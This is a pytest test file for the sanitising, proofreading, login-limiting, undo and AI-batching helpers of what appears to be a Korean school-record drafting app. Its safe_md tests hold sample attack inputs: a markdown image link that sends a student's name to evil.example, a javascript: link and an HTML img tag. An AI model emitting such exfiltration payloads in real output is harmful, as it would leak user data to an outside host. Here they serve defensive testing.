# -*- coding: utf-8 -*-
"""core.appkit 단위 테스트: safe_md·오탈자 단일 치환·암호 제한·되돌리기 서명·일괄 중단·모델 주입."""
import threading

import pytest

from core import appkit
from core.appkit import (
    AiBudgetExceeded,
    BatchAborted,
    BatchControl,
    CallMeter,
    GlobalFailureCounter,
    LoginLimiter,
    apply_proofread_items,
    cap_text,
    clear_undo,
    defang_md,
    safe_md,
    text_sig,
    undo_context,
    undo_visible,
    wrap_ai,
)
from core.gemini import GeminiCreditError
from core.undo import push_undo


# ── safe_md ──
def test_safe_md_neutralizes_image_exfiltration():
    s = safe_md("좋음 ![x](https://evil.example/?n=홍길동) 끝")
    assert "](" not in s.replace("\\]\\(", "")
    assert "https://" not in s
    assert "\\!" in s and "\\[" in s
    assert "홍길동" in s  # 보이는 글자는 유지


def test_safe_md_neutralizes_links_html_and_www():
    s = safe_md("[클릭](javascript:alert(1)) <img src=x> www.evil.com $x$")
    assert "javascript:" not in s
    assert "\\<img" in s and s.count("<img") == s.count("\\<img")
    assert "www." not in s
    assert "\\$" in s


def test_safe_md_handles_none_and_numbers():
    assert safe_md(None) == ""
    assert safe_md(4) == "4"


def test_defang_md_keeps_bold_but_blocks_links():
    s = defang_md("**굵게** ![a](http://x.y/z)")
    assert s.startswith("**굵게**")
    assert "http://" not in s and "\\[" in s


def test_cap_text():
    assert cap_text("abc", 2) == ("ab", True)
    assert cap_text("abc", 5) == ("abc", False)


# ── 오탈자 단일 치환 ──
def test_proofread_replaces_only_unique_occurrence():
    text = "실험을 하엿다. 결과를 정리함."
    res = apply_proofread_items(text, [{"wrong": "하엿다", "correct": "하였다"}])
    assert res["text"] == "실험을 하였다. 결과를 정리함."
    assert len(res["applied"]) == 1


def test_proofread_skips_ambiguous_and_reports():
    text = "되요 그리고 또 되요"
    res = apply_proofread_items(text, [{"wrong": "되요", "correct": "돼요"}])
    assert res["text"] == text  # 모든 곳을 바꾸지 않는다
    assert len(res["ambiguous"]) == 1


def test_proofread_uses_context_when_given():
    text = "되요 그리고 또 되요"
    res = apply_proofread_items(
        text, [{"wrong": "되요", "correct": "돼요", "context": "또 되요"}]
    )
    assert res["text"] == "되요 그리고 또 돼요"


def test_proofread_missing():
    res = apply_proofread_items("abc", [{"wrong": "zz", "correct": "y"}])
    assert res["missing"] and res["text"] == "abc"


# ── 암호 제한 ──
class _Clock:
    def __init__(self):
        self.t = 1000.0

    def __call__(self):
        return self.t


def test_login_limiter_backoff_and_lockout():
    clock = _Clock()
    lim = LoginLimiter(max_fails=3, lockout_s=60, base_delay=0.5, max_delay=10, clock=clock)
    st = {}
    assert lim.delay_for(st) == 0
    lim.record_failure(st)
    assert lim.delay_for(st) == 0.5
    lim.record_failure(st)
    assert lim.delay_for(st) == 1.0
    assert lim.locked_for(st) == 0
    lim.record_failure(st)
    assert lim.locked_for(st) == pytest.approx(60)
    clock.t += 61
    assert lim.locked_for(st) == 0 and st["fails"] == 0
    lim.record_failure(st)
    lim.record_success(st)
    assert lim.delay_for(st) == 0


def test_login_limiter_delay_capped():
    lim = LoginLimiter(max_fails=100, base_delay=0.5, max_delay=10)
    st = {"fails": 30}
    assert lim.delay_for(st) == 10


def test_global_failure_counter_penalty_after_spike():
    clock = _Clock()
    g = GlobalFailureCounter(window_s=60, threshold=3, step=1.0, max_penalty=5, clock=clock)
    for _ in range(2):
        g.record()
    assert g.penalty() == 0
    g.record()
    assert g.penalty() == 1.0
    clock.t += 120
    assert g.penalty() == 0


# ── 되돌리기 서명 ──
def test_undo_context_clears_stack_on_new_input():
    store = {}
    assert undo_context(store, "draft_text", text_sig("A")) is False
    push_undo(store, "draft_text", "A의 이전 초안")
    assert undo_context(store, "draft_text", text_sig("A")) is True
    assert undo_visible(store, "draft_text", text_sig("A"))
    assert not undo_visible(store, "draft_text", text_sig("B"))
    # 다른 학생 입력 → 스택 비움
    assert undo_context(store, "draft_text", text_sig("B")) is False
    assert not undo_visible(store, "draft_text")
    push_undo(store, "draft_text", "x")
    clear_undo(store, "draft_text")
    assert not undo_visible(store, "draft_text")


def test_text_sig_boundaries():
    assert text_sig("ab", "c") != text_sig("a", "bc")
    assert text_sig(["a"]) == text_sig(("a",))


# ── 일괄 중단 · 호출 상한 · 모델 주입 ──
def test_batch_control_aborts_on_credit_error():
    ctl = BatchControl()
    ctl.note_error(GeminiCreditError("credit"))
    assert ctl.aborted
    with pytest.raises(BatchAborted):
        ctl.check()
    assert ctl.skipped == 1


def test_batch_control_aborts_on_auth_error():
    ctl = BatchControl()
    ctl.note_error(PermissionError("401 UNAUTHENTICATED"))
    assert ctl.aborted and "401" in ctl.reason


def test_batch_control_rate_limit_streak():
    ctl = BatchControl(max_rate_streak=3)
    for _ in range(2):
        ctl.note_error(RuntimeError("429 RESOURCE_EXHAUSTED"))
    ctl.note_ok()
    for _ in range(2):
        ctl.note_error(RuntimeError("429 RESOURCE_EXHAUSTED"))
    assert not ctl.aborted
    ctl.note_error(RuntimeError("429 RESOURCE_EXHAUSTED"))
    assert ctl.aborted


def test_batch_control_ignores_ordinary_errors():
    ctl = BatchControl()
    ctl.note_error(ValueError("bad json"))
    assert not ctl.aborted


def test_call_meter_cap():
    m = CallMeter(2)
    m.take()
    m.take()
    with pytest.raises(AiBudgetExceeded):
        m.take()
    assert m.near_limit()


def test_wrap_ai_injects_model_meters_and_aborts():
    calls = []

    def fake(text, key, **kw):
        calls.append(kw.get("model"))
        if text == "boom":
            raise GeminiCreditError("credit")
        return text

    meter = CallMeter(10)
    holder = {"ctl": BatchControl()}
    w = wrap_ai(fake, meter=meter, model_getter=lambda: "m-1", batch_getter=lambda: holder["ctl"])
    assert w("a", "k") == "a"
    assert calls == ["m-1"]
    assert w("a", "k", model="explicit") == "a"
    assert calls[-1] == "explicit"
    with pytest.raises(GeminiCreditError):
        w("boom", "k")
    with pytest.raises(BatchAborted):
        w("a", "k")
    assert len(calls) == 3  # 중단 후에는 호출하지 않음
    assert meter.n == 3


def test_wrap_ai_thread_safe_meter():
    meter = CallMeter(1000)
    w = wrap_ai(lambda: 1, meter=meter)
    ts = [threading.Thread(target=lambda: [w() for _ in range(50)]) for _ in range(8)]
    for t in ts:
        t.start()
    for t in ts:
        t.join()
    assert meter.n == 400


def test_mode_labels_constants():
    assert appkit.MODE_DRAFT == "✍️ 초안 쓰기 (세특·창체·행특)"
    assert appkit.MODE_DRAFT in appkit.MODE_OPTIONS
    assert appkit.MODE_OPTIONS[0] == appkit.MODE_REVIEW
